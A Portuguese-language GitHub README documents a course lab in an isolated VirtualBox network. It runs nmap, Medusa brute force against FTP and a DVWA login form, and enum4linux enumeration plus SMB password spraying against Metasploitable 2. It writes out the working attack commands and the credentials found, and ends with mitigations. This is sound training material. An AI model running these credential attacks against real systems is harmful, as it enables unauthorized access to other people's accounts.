# Força Bruta e Password Spraying com Kali Linux e Medusa

![Kali Linux](https://img.shields.io/badge/Kali%20Linux-557C94?style=flat-square&logo=kalilinux&logoColor=white)
![VirtualBox](https://img.shields.io/badge/VirtualBox-183A61?style=flat-square&logo=virtualbox&logoColor=white)
![Medusa v2.3](https://img.shields.io/badge/Medusa-v2.3-b91c1c?style=flat-square)
![Ambiente](https://img.shields.io/badge/Ambiente-Laboratório%20Isolado-334155?style=flat-square)

Projeto prático do desafio da [DIO (Digital Innovation One)](https://www.dio.me/). Montei um laboratório local com **Kali Linux**, **Metasploitable 2** e **DVWA** para testar credenciais em três frentes — **FTP**, **formulário web** e **SMB** — usando o **Medusa**, documentar o que aconteceu em cada execução e levantar as proteções que evitariam esse tipo de acesso.

## Sumário

- [Aviso Ético](#aviso-ético)
- [Ambiente e Ferramentas](#ambiente-e-ferramentas)
- [Estrutura do Repositório](#estrutura-do-repositório)
- [Reconhecimento Inicial](#reconhecimento-inicial)
- [Cenários Testados](#cenários-testados)
  - [1. Força Bruta em FTP](#1-força-bruta-em-ftp)
  - [2. Força Bruta em Formulário Web (DVWA)](#2-força-bruta-em-formulário-web-dvwa)
  - [3. Enumeração SMB e Password Spraying](#3-enumeração-smb-e-password-spraying)
- [Riscos e Mitigações](#riscos-e-mitigações)
- [O Que Aprendi](#o-que-aprendi)
- [Referências](#referências)
- [Autor](#autor)

## Aviso Ético

Todos os testes aqui foram feitos apenas para estudo, dentro de uma rede virtual isolada (*Host-Only*) no VirtualBox, contra máquinas intencionalmente vulneráveis (**Metasploitable 2** e **DVWA**).

## Ambiente e Ferramentas

Configurei duas VMs no **VirtualBox** na mesma rede **Host-Only** (`192.168.56.0/24`), sem exposição externa.

```mermaid
flowchart LR
    Host["Máquina Host<br/>(VirtualBox - Host-Only)"]
    Kali["Kali Linux<br/>IP: 192.168.56.x"]
    Target["Metasploitable 2<br/>IP: 192.168.56.101<br/>(FTP / SSH / HTTP / SMB)"]

    Host --- Kali
    Host --- Target
    Kali -- "ping / Nmap / Medusa<br/>Portas 21, 22, 80, 139, 445" --> Target
```

| VM | Papel | Rede | Endereço IP |
| :--- | :--- | :--- | :--- |
| **Kali Linux** | Origem dos testes | Host-Only | `192.168.56.0/24` |
| **Metasploitable 2** | Alvo (FTP, SSH, DVWA, SMB) | Host-Only | `192.168.56.101` |

| Ferramenta | Uso no laboratório |
| :--- | :--- |
| VirtualBox | Isolamento das VMs em rede interna |
| `ping` | Confirmação de conectividade com o alvo |
| Nmap 7.98 | Descoberta de portas abertas e versões de serviços |
| Medusa v2.3 | Testes automatizados de autenticação (FTP, HTTP e SMB) |
| `enum4linux` / `smbclient` | Enumeração de usuários e validação de acesso SMB |

## Estrutura do Repositório

```text
.
├── docs/
│   └── mitigacoes.md
├── images/
│   ├── README.md
│   ├── 01-ping-conectividade.png
│   ├── 02-nmap-recon.png
│   ├── 03-ftp-medusa.jpg
│   ├── 04-ftp-login.png
│   ├── 05-dvwa-inspect.png
│   ├── 06-dvwa-login-failed.png
│   ├── 07-dvwa-medusa.jpg
│   ├── 08-dvwa-login.png
│   ├── 09-smb-enumeracao.png
│   └── 10-smb-spraying.png
├── wordlists/
│   ├── users.txt
│   └── pass.txt
├── LICENSE
└── README.md
```

## Reconhecimento Inicial

### Teste de conectividade (`ping`)

Comecei disparando 3 pacotes ICMP para confirmar que o alvo respondia na rede interna:

```bash
ping -c 3 192.168.56.101
```

Resultado: `3 packets transmitted, 3 received, 0% packet loss` (`ttl=64`, `rtt min/avg/max = 0.515/6.862/19.521 ms`).

![Teste de conectividade com ping -c 3](images/01-ping-conectividade.png)

### Varredura de portas (`nmap`)

Com o host acessível, rodei o Nmap com detecção de versões (`-sV`) nas portas usadas no laboratório:

```bash
nmap -sV -p 21,22,80,445,139 192.168.56.101
```

Saída do Nmap 7.98 (latência `0.0010s`, tempo total `12.24s`), sistema identificado como `Unix, Linux` (`cpe:/o:linux:linux_kernel`):

| Porta | Estado | Serviço | Versão detectada |
| :--- | :--- | :--- | :--- |
| `21/tcp` | `open` | `ftp` | `vsftpd 2.3.4` |
| `22/tcp` | `open` | `ssh` | `OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)` |
| `80/tcp` | `open` | `http` | `Apache httpd 2.2.8 ((Ubuntu) DAV/2)` |
| `139/tcp` | `open` | `netbios-ssn` | `Samba smbd 3.X - 4.X (workgroup: WORKGROUP)` |
| `445/tcp` | `open` | `netbios-ssn` | `Samba smbd 3.X - 4.X (workgroup: WORKGROUP)` |

![Varredura Nmap nas portas 21, 22, 80, 445 e 139](images/02-nmap-recon.png)

## Cenários Testados

### 1. Força Bruta em FTP

#### Etapa A — Verificação do serviço

Antes de automatizar, testei a porta `21` manualmente com `ftp 192.168.56.101`. O servidor respondeu com o banner `220 (vsFTPd 2.3.4)` e pediu credenciais, confirmando que aceitava login direto.

#### Etapa B — Wordlists

Criei duas listas pequenas com usuários e senhas comuns:

```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```

Os arquivos também estão versionados em [`wordlists/users.txt`](./wordlists/users.txt) e [`wordlists/pass.txt`](./wordlists/pass.txt).

#### Etapa C — Execução com Medusa

Rodei o módulo `ftp` com 6 threads em paralelo (`-t 6`):

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```

Flags usadas:
- `-h`: IP do alvo;
- `-U` / `-P`: listas de usuários e senhas;
- `-M ftp`: módulo do protocolo FTP;
- `-t 6`: número de threads simultâneas.

Saída do Medusa v2.3:

```text
2026-12-19 18:10:58 ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

![Criação das wordlists e execução do Medusa no módulo FTP](images/03-ftp-medusa.jpg)

#### Etapa D — Validação manual

Testei a credencial retornada diretamente pelo cliente FTP:

```bash
ftp 192.168.56.101
```

Com `msfadmin` / `msfadmin`, o servidor respondeu `230 Login successful.` → `Remote system type is UNIX.` e liberou o prompt `ftp>`.

![Validação manual de login FTP com sucesso](images/04-ftp-login.png)

O impacto aqui vai além de ler arquivos: dependendo das permissões da conta — ou de falhas conhecidas em versões antigas como `vsftpd 2.3.4` — o acesso pode evoluir para controle bem mais amplo da máquina.

### 2. Força Bruta em Formulário Web (DVWA)

#### Etapa A — Inspeção da requisição

Abri o DVWA (`http://192.168.56.101/dvwa/login.php`) e enviei um login falso (`user` / `senha123`) com o DevTools aberto em **Network** para ver o formato esperado pelo servidor:

- **Endpoint:** `login.php` (método `POST`, resposta `302` ao submeter);
- **Form data:** `username`, `password` e `Login=Login`;
- **Mensagem de falha na tela:** `Login failed` (além de o rodapé da própria página mostrar a dica `Hint: default username is 'admin' with password 'password'`).

![Inspeção dos parâmetros da requisição de login no DVWA](images/05-dvwa-inspect.png)

![Mensagem de erro Login failed no formulário do DVWA](images/06-dvwa-login-failed.png)

#### Etapa B — Wordlists

Reutilizei os mesmos arquivos [`wordlists/users.txt`](./wordlists/users.txt) e [`wordlists/pass.txt`](./wordlists/pass.txt) criados na etapa de FTP.

#### Etapa C — Execução com Medusa

Tentei rodar o Medusa contra o endpoint `login.php` usando o módulo `-M http`:

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login failed' -t 6
```

No print real da execução houve também um problema de aspas/crase na linha de comando somado ao uso do módulo `-M http` em vez de `-M web-form`. Por causa disso, o Medusa v2.3 recusou `PAGE` e `FAIL=Login failed` e marcou várias combinações como sucesso:

```text
WARNING: Invalid method: PAGE.
WARNING: Invalid method: FAIL=Login failed.
...
2026-12-19 20:06:44 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: msfadmin Password: password [SUCCESS]
2026-12-19 20:06:44 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: user Password: msfadmin [SUCCESS]
2026-12-19 20:06:44 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: admin Password: 123456 [SUCCESS]
2026-12-19 20:06:44 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: admin Password: password [SUCCESS]
2026-12-19 20:06:44 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: root Password: password [SUCCESS]
2026-12-19 20:06:44 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: root Password: 123456 [SUCCESS]
2026-12-19 20:06:44 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: msfadmin Password: 123456 [SUCCESS]
2026-12-19 20:06:45 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: user Password: qwerty [SUCCESS]
2026-12-19 20:06:45 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: user Password: 123456 [SUCCESS]
```

![Execução do Medusa no módulo HTTP contra o login do DVWA](images/07-dvwa-medusa.jpg)

> Quando o filtro de erro não é aplicado direito, a ferramenta cospe falsos positivos sem parar. Em formulários HTML no Medusa, vale conferir os parâmetros aceitos pelo módulo `-M web-form` (`medusa -M web-form -q`) e **sempre** confirmar manualmente antes de considerar uma credencial válida.

#### Etapa D — Validação manual

Testando no navegador, a credencial válida foi `admin` / `password`. O painel abriu com a mensagem `You have logged in as 'admin'`, dando acesso a todos os módulos do DVWA (`Command Execution`, `File Inclusion`, `SQL Injection`, `Upload`, entre outros).

![Validação manual de login bem-sucedido no DVWA](images/08-dvwa-login.png)

### 3. Enumeração SMB e Password Spraying

#### Etapa A — Enumeração de usuários (`enum4linux`)

Em vez de chutar logins às cegas, rodei o `enum4linux` contra o serviço Samba (`139`/`445`) e salvei a saída em arquivo de texto para extrair as contas válidas:

```bash
enum4linux -U 192.168.56.101 | tee enum4linux_output.txt
```

O comando retornou **35 usuários** do sistema no formato `user:[nome] rid:[hex]`, incluindo contas comuns e de serviço como `root` (`0x3e8`), `msfadmin` (`0xbb8`), `user` (`0xbba`), `service` (`0xbbc`), `postgres` (`0x4c0`), `mysql` (`0x4c2`), `tomcat55` (`0x4c4`) e `ftp` (`0x4be`).

![Enumeração de usuários SMB com enum4linux](images/09-smb-enumeracao.png)

#### Etapa B — Preparação das listas

A partir desse resultado, criei dois arquivos para o *password spraying*:
- `smb_users.txt` — com os usuários coletados na enumeração do `enum4linux`;
- `senhas_spray.txt` — com uma lista curta de senhas comuns para testar contra vários usuários, em vez de concentrar muitas tentativas em uma única conta.

Resultado obtido no Medusa:

```text
2026-12-19 20:43:54 ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

![Execução do password spraying SMB com Medusa](images/10-smb-spraying.png)

#### Etapa C — Password spraying com Medusa (`smbnt`)

Como `-P` recebe um arquivo por execução, rodei o módulo `smbnt` em rodadas separadas usando cada lista de senhas:

```bash
medusa -h 192.168.56.101 -U users_smb.txt -P pass1.txt -M smbnt -t 6
medusa -h 192.168.56.101 -U users_smb.txt -P pass2.txt -M smbnt -t 6
```

Resultado obtido no Medusa:

```text
2026-12-19 20:43:54 ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

![Execução do password spraying SMB com Medusa](images/10-smb-spraying.png)

#### Etapa D — Conferência de privilégio (`smbclient`)

A própria saída do Medusa já confirmou `ADMIN$ - Access Allowed` para `msfadmin:msfadmin`. Para listar manualmente os compartilhamentos e validar quais recursos ficam acessíveis com essa credencial, o comando usado é:

```bash
smbclient -L //192.168.56.101 -U msfadmin
```

## Riscos e Mitigações

| Cenário | Problema observado | Impacto | Como mitigar |
| :--- | :--- | :--- | :--- |
| **FTP (`21`)** | Credencial fraca (`msfadmin`/`msfadmin`), sem limite de tentativas, `vsftpd 2.3.4` desatualizado e tráfego em texto claro | Alto — acesso a arquivos e risco de exploração da versão antiga | Trocar por **SFTP/FTPS**, atualizar ou desativar serviços legados, exigir senhas fortes, usar *Fail2ban* e restringir acesso via firewall/VPN |
| **DVWA / Login (`80`)** | `login.php` via `POST` sobre **HTTP** (sem TLS), sem *rate limiting*, bloqueio temporário, CAPTCHA ou MFA; credencial padrão `admin`/`password` com dica na tela | Alto — tomada de conta administrativa e tráfego legível na rede | Ativar **HTTPS**, implementar *rate limiting*, bloqueio progressivo e MFA, remover credenciais padrão/dicas e manter proteção CSRF *(obs.: no módulo interno Brute Force do DVWA também há uso de `GET`, que expõe parâmetros na URL e em logs)* |
| **SMB (`139`/`445`)** | Enumeração anônima de 35 contas e reutilização da mesma senha fraca do FTP (`msfadmin`/`msfadmin`) com acesso a `ADMIN$` | Crítico — movimentação lateral e acesso administrativo a compartilhamentos | Desabilitar SMBv1 e sessões nulas (*null sessions*), ativar **SMB Signing**, evitar reutilização de senhas, restringir portas `139`/`445` à rede interna, aplicar menor privilégio e monitorar falhas de logon |

Detalhes adicionais em [`docs/mitigacoes.md`](./docs/mitigacoes.md).

## O Que Aprendi

- **FTP (`21`):** com `vsftpd` aberto e senha igual ao nome de usuário (`msfadmin:msfadmin`), 6 threads no Medusa acharam o acesso na hora. O que mais pesa não é só a ferramenta, mas deixar um serviço legado exposto sem bloqueio de tentativas.
- **DVWA (`80`):** inspecionar o `POST` no DevTools mostra o quão simples é mapear um formulário de login, mas o erro com `-M http` no Medusa v2.3 deixou claro o perigo de confiar em saída automatizada sem conferir — os `WARNING: Invalid method` geraram oito falsos positivos entre as nove linhas `[SUCCESS]` exibidas, e só validando no navegador separei a credencial real (`admin:password`).
- **SMB (`139`/`445`):** encadear `enum4linux` + Medusa muda o jogo porque você já entra sabendo os 35 usuários existentes na máquina em vez de desperdiçar tentativa com nomes aleatórios. Além disso, a mesma credencial `msfadmin:msfadmin` funcionou tanto no FTP quanto no SMB (com `ADMIN$ - Access Allowed`), mostrando na prática como senha reutilizada amplia o estrago entre serviços.
- **Visão geral de defesa:** uma medida isolada raramente segura o ataque. Senha forte e única por serviço, MFA, *rate limiting*, serviços atualizados, HTTPS/SFTP e monitoramento precisam trabalhar juntos.

## Referências

- [Kali Linux — Site Oficial](https://www.kali.org/)
- [Medusa — Documentação Oficial](http://www.foofus.net/jmk/medusa/medusa.html)
- [Medusa — Repositório Oficial (GitHub)](https://github.com/jmk-foofus/medusa)
- [DVWA — Damn Vulnerable Web Application](http://www.dvwa.co.uk/)
- [Nmap — Manual Oficial](https://nmap.org/book/)
- [OWASP Authentication Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html)

## Autor

**Patrick Machado dos Santos**

[![GitHub](https://img.shields.io/badge/GitHub-stizie-181717?style=flat-square&logo=github&logoColor=white)](https://github.com/stizie)

Licenciado sob [MIT](./LICENSE).
